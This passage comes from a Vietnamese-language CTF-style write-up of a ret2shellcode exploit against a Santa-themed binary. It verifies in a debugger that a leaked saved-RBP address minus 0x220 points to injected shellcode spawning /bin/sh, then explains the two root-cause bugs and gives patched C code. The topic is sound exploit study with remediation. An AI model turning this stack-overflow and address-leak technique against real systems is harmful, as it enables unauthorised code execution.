+ Hệ điều hành - kiến trúc.
+ Cấu hình biên dịch và các cơ chế bảo vệ.
+ Cách khởi chạy chương trình.
+ Phương pháp thu thập dữ liệu và công cụ quan sát.

Tiêu chí đánh giá để kết luận sự thành công của đối tượng bao gồm:
+ Khoảng cách tĩnh vừa đủ để padding đúng vùng địa chỉ trả về trên khung ngăn xếp.
+ Địa chỉ trả về chứa địa chỉ trỏ đến shellcode.
+ Shellcode phải chạy ổn định các lệnh hợp ngữ được gia công ban đầu.
+ Giao tiếp hai chiều phải gửi lệnh và nhận lại kết quả từ chương trình mục tiêu.
+ Phải vào được `/bin/sh` mới có thể xác minh công đoạn khai thác hoàn tất.

### 6.3 Kết quả quan sát

Tôi sẽ thực hiện kiểm thử bằng cách khởi chạy mã khai thác, thêm cơ chế gửi tín hiệu SIGSTOP khi thực hiện việc này:

<a id="hinh-63-1"></a>

<p align="center">
	<kbd>
	<img src="image/image18.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.3a: chạy mã khai thác đã được nhận tín hiệu stop.</b>
</p>

kết quả sau khi thêm cơ chế gửi tín hiệu, nó được dừng và hiển thị mã định danh tiến trình. Tiếp đến, tôi sử dụng trình gỡ lỗi để làm việc với mã định danh ấy, theo dõi luồng thực thi đến `execl()`:

<a id="hinh-63-2"></a>

<p align="center">
	<kbd>
	<img src="image/image19.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.3b: khoảnh khắc chuyển sang chương trình mục tiêu.</b>
</p>

đầu tiên, tôi cần đặt điểm dừng ngay tại hàm `read()` trong `get_wish()` và thực thi qua nó, để kiểm tra shellcode có được đưa vào đúng vùng đệm thỏa mãn khoảng cách tĩnh `0x220` byte không:

<a id="hinh-63-3"></a>

<p align="center">
	<kbd>
	<img src="image/image20.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.3c: thực thi qua hàm read() trong get_wish().</b>
</p>

kết quả cho thấy, có chuỗi ký tự `0x732f6e69622fbb48` đã xuất hiện đầu vùng đệm, tôi sẽ dùng lệnh `x/10i` để diễn giải nó sang hợp ngữ cho mục đích kiểm chứng đó có phải shellcode mà tôi đã gia công trong mã khai thác:

<a id="hinh-63-4c"></a>

<p align="center">
	<kbd>
	<img src="image/image22.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.3d: kiểm chứng chuỗi ký tự với x/10i.</b>
</p>

điều đó cho thấy nó đúng là đoạn shellcode mà tôi gia công. Song với đó, mã khai thác của tôi cũng hiển thị một số thông tin khi hàm `read()` được thực thi:

<a id="hinh-63-4"></a>

<p align="center">
	<kbd>
	<img src="image/image21.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.3e: thông tin tại mã khai thác.</b>
</p>

điều đầu tiên, tôi nhận thấy nó đã padding 520 byte và kích thước của shellcode là 30 byte bao gồm cả dữ liệu rò rỉ, lấy 6 byte đầu của chuỗi ấy tôi được `0x7fff57ed2d60`. Để kiểm chứng khoảng cách tĩnh, tôi sẽ dùng hiệu giữa chuỗi rò rỉ và địa chỉ bộ đệm:

<a id="hinh-63-5"></a>

<p align="center">
	<kbd>
	<img src="image/image23.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.3f: hiệu giữa chuỗi rò rỉ và địa chỉ bộ đệm.</b>
</p>

kết quả là 0. Tôi sẽ giải thích nó như sau, liên hệ với mã khai thác trước đó, tôi có lấy hiệu của `stack_leak` và `0x220` cụ thể tại đoạn:

```c
*stack_leak -= 0x220;
```

do lúc đầu dữ liệu rò rỉ tại saved RBP nằm cao hơn so với khu vực vùng đệm, tôi trừ đi để trỏ đến đầu của vùng đệm. Vì thế, khi chương trình in ra giá trị rò rỉ, lấy dữ liệu sau khi trừ, hiệu đi tiếp địa chỉ của vùng đệm như trên ra kết quả 0, cũng như chứng minh được rằng dữ liệu bị rò rỉ tương đương với địa chỉ vùng đệm mà shellcode được chêm vào. Nếu dữ liệu rò rỉ trùng vơi địa chỉ chứa shellcode, mà padding đến địa chỉ trả về trên khung ngăn xếp lại là dữ liệu ấy thì đó chính là bằng chứng khoảng cách tĩnh đã được xem là chính xác.

Tiếp theo, để kiểm chứng địa chỉ trả về có bị ghi đè không, tôi dùng lệnh `ni` để chạy đến instruction `ret`, sau đó kiểm tra giá trị của RSP:

<a id="hinh-63-6"></a>

<p align="center">
	<kbd>
	<img src="image/image24.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.3fa: kiểm chứng địa chỉ trả về.</b>
</p>

như thế, địa chỉ trả về sẽ được ghi đè nếu `ret` được thực thi và tôi cũng có hai bằng chứng:
+ Giá trị RSP là `0x7fff57ed2f68` mà địa chỉ ấy lại trỏ bắc cầu qua vùng shellcode có trung gian là `0x7fff57ed2d60`.
+ Màn hình hiển thị của Pwndbg in dấu mũi tên các instruction thực thi kế tiếp, là các lệnh hợp ngữ thực thi `/bin/sh`.

Bây giờ, tôi sẽ kiểm chứng shellcode có hoạt động đúng như kỳ vọng không bằng cách thực thi hết chương trình với lệnh `c`:

<a id="hinh-63-7"></a>

<p align="center">
	<kbd>
	<img src="image/image25.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.3fb: kiểm chứng shellcode.</b>
</p>

kết quả cho thấy, một chương trình mới tên là `/bin/sh` được hiện ra và thực thi, chứng minh shellcode đã hoạt động đúng. Cuối cùng, tôi sẽ kiểm chứng cơ chế giao tiếp hai chiều bằng cách khởi chạy chính thức mã khai thác (bỏ cơ chế gửi tín hiệu):

<a id="hinh-63-8"></a>

<p align="center">
	<kbd>
	<img src="image/image26.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.3fc: kiểm chứng cơ chế giao tiếp hai chiều.</b>
</p>

như thế, đoạn mã khai thác đã hoạt động ổn định và đúng như kỳ vọng của tôi. Dựa vào đó, tôi sẽ đối chiếu với giả thuyết ban đầu tại mục `6.4`.

### 6.4 Đối chiếu với giả thuyết ban đầu

Dựa vào kết quả kiểm chứng, nó phù hợp khi đối chiếu với giả thuyết ban đầu tại mục [3.2](#32-vì-sao-bài-này-lại-cần-đến-việc-leak-địa-chỉ-của-ngăn-xếp), [5.3](#53-cơ-chế-tự-động-điền-tham-số). Vì nếu không có công đoạn tính toán nên địa chỉ thật, tôi sẽ rất khó khai thác vì địa chỉ sẽ bị làm rối mỗi lần chạy - không thể cố định để trỏ đến shellcode, và việc lựa chọn saved RBP khi được vận dụng làm nơi rò rỉ dữ liệu trên ngăn xếp, ít rủi ro hơn vì nó ít khi bị ảnh hưởng từ các môi trường bên ngoài lẫn chương trình nên tỷ lệ rò rỉ dữ liệu có ích sẽ cao hơn. Do đó, tôi lập bảng đối chiếu như sau:

| Giả thuyết ban đầu | Kết quả kiểm chứng | Đánh giá |
|-|-|-|
| Do cơ chế làm rối địa chỉ nên cần phải có dữ liệu rò rỉ | Hiệu của dữ liệu rò rỉ và địa chỉ vùng chứa shellcode ra kết quả 0 | Phù hợp |
| Saved RBP là vùng rò rỉ ổn định hơn | Hai lần chạy mã khai thác đều thành công | Có thể phù hợp nhưng không thể kết luận tuyệt đối chúng ổn định cho tất cả lần chạy sau này |

### 6.5 Sai lệch, giới hạn và khả năng tái lập

Tôi đã hoàn tất đoạn mã khai thác và chúng cho ra kết quả đúng như kỳ vọng. Tuy nhiên, không thể kết luận tuyệt đối hóa tính ổn định của nó nếu chúng được thực hiện với môi trường khác. Các giới hạn có thể liệt kê bao gồm:
+ Chỉ thử nghiệm trên một binary cụ thể.
+ Chỉ kiểm tra trên một cấu hình hệ thống.
+ Số lần chạy còn ít.
+ Chưa kiểm chứng trên những phiên bản compiler hoặc môi trường khác.

Cùng với đó tôi cũng liệt kê thêm sai lệch như:

+ `read()` không đảm bảo trả về đủ số byte được yêu cầu.
+ Dữ liệu trong buffer có thể chưa được khởi tạo.
+ Việc phân tích byte sai thứ tự có thể tạo ra địa chỉ sai.
+ Kết quả có thể bị ảnh hưởng bởi cách chương trình được khởi chạy.

Về khả năng tái lập, cần phải đảm bảo đúng môi trường bắt buộc như linux kiến trúc x86-64, sha256sum và thực hiện đúng các bước thực hiện được nghiên cứu trong bài báo.

## 7.Tổng kết và kiến nghị
### 7.1 Kết quả đạt được

Những kết quả đạt được trong nghiên cứu, bao gồm:
+ Tính được khoảng cách tĩnh giữa dữ liệu rò rỉ và địa chỉ vùng đệm chứa shellcode.
+ Gia công thành công đoạn mã khai thác.
+ Có kết quả khai thác thành công.
+ Đã phân tích được cơ chế hoạt động của mục tiêu.
+ Đã tìm và phân tích được hai lỗi bảo mật trong chương trình mục tiêu.
+ Đã xác định được những giới hạn của phương pháp thực nghiệm.

### 7.2 Nguyên nhân và tác động của lỗ hổng

Nguyên nhân cho sự xuất hiện của lỗi bảo mật là do hàm `get_name()` không cung cấp ký tự ngắt chuỗi, chúng sử dụng system call `read()` nhưng hàm đó không tự động thêm ký tự ngắt chuỗi đúng cách - tạo cơ hội cho `%s` đọc vượt mảng sang các dữ liệu khác trên ngăn xếp, song với hàm `get_wish()` cho phép ghi vào số ký tự nhiều hơn kích thước của bộ đệm, gây nên lỗi tràn bộ đệm. Ngoài ra, chương trình còn không có cơ chế bảo mật như canary/shadow stack để ngăn chặn kịp thời việc ghi đè các vùng ngăn xếp lân cận, khiến cuộc tấn công trở nên dễ dàng và nguy hiểm hơn.

Do đó, hai lỗ hổng kết hợp lại sẽ gây tác động đến bảo mật nghiêm trọng, nó vượt qua cơ chế làm rối địa chỉ, gây tràn bộ đệm để trỏ đến shellcode và có thể chiếm một phần quan trọng trong hệ thống - tạo cơ hội cho kẻ tấn công đánh cắp thông tin, dữ liệu nếu thuộc hạ tầng doanh nghiệp thì điều này trở nên tồi tệ hơn.

### 7.3 Biện pháp khắc phục và phòng ngừa

Để ngăn ngừa lỗ hổng, cần phải thêm vào ký tự ngắt chuỗi hợp lệ chẳng hạn như `arr[n] = '\0';` tránh việc ký tự `%s` đọc vượt sang các dữ liệu ngoài mảng, chú ý rõ giá trị đọc vào của `read()` và kích thước thực tế của bộ đệm, an toàn hơn hết nên sử dụng `fgets()` cho việc đọc chuỗi đầu vào. Khi biên dịch đoạn mã, cần mặc địch và tăng cường các cơ chế bảo mật nhị phân quan trọng như (stack canaries, PIE, NX) để tránh các cuộc tấn công không mong muốn.

Dựa vào đó, tôi sẽ khắc phục lại hai hàm `get_name()` và `get_wish()` như sau:

```c
//get_name()


void get_name(void){
  int n = 80;
  char local_58 [n];
  
  puts("What\'s your name?");
  printf("> ");
  read(0,local_58,n);
  local_58[n-1] = '\0'; //Thêm null-byte kết thúc chuỗi.

  printf("Hello %sI have a message from santa:\n",local_58);
  puts("----------------------------------------------------------");
  puts(
      "| Due to your good behavior, I will give you a wish.     |\n| You can wish for anything you want and I will give you |\n| that as a gift for being a good boy!                   |"
      );
  puts("----------------------------------------------------------");
  return;
}

//get_wish()

void get_wish(void){
  undefined1 local_208 [512];
  
  puts("What do you want for christmas?");
  printf("> ");
  fgets(local_208,sizeof(local_208),stdin);  // Đọc đúng kích thước vùng đệm.
  return;
}

```

Như thế, đoạn mã đã trở nên an toàn với một chút sữa đổi trên.

### 7.4 Hạn chế của nghiên cứu

Bài báo này chỉ nêu rõ hướng nghiên cứu bài ret2shellcode, những đặc điểm mà nó chưa giải quyết được bao gồm:
+ Chỉ phân tích một binary.
+ Chưa thử nghiệm trên nhiều môi trường khác.
+ Chưa thử nghiệm khi giao tiếp qua mạng.

### 7.5 Hướng nghiên cứu tiếp theo

Dựa vào các dữ liệu nghiên cứu hiện tại, chúng cũng có thể mở rộng sang các hướng nghiên cứu tiếp theo như:
+ Nghiên cứu và cải tiến đoạn mã khai thác có tính năng giao tiếp qua mạng.
+ Thử nghiệm trên nhiều hệ thống có cùng hệ điều hành khác.
+ Nghiên cứu quy trình tấn công ROPchain mạnh hơn khi có địa chỉ trỏ đến vùng shellcode.

## 8.Tài liệu tham khảo

Jonathan Hữu trí - Pwner : https://www.youtube.com/watch?v=xzkqhLv1kCE

[^bel]: BEL (Bell) là ký tự điều khiển ASCII có giá trị `0x07`, thông thường biểu diễn `\a` trong bộ nhớ. Tính năng điển hình là khi được in ra terminal hoặc console hỗ trợ, nó yêu cầu phát ra tiếng bíp/chuông ngắn hoặc nháy cảnh báo (tùy trình giả lập terminal, cấu hình âm thanh hoặc OS có bật bell hay không).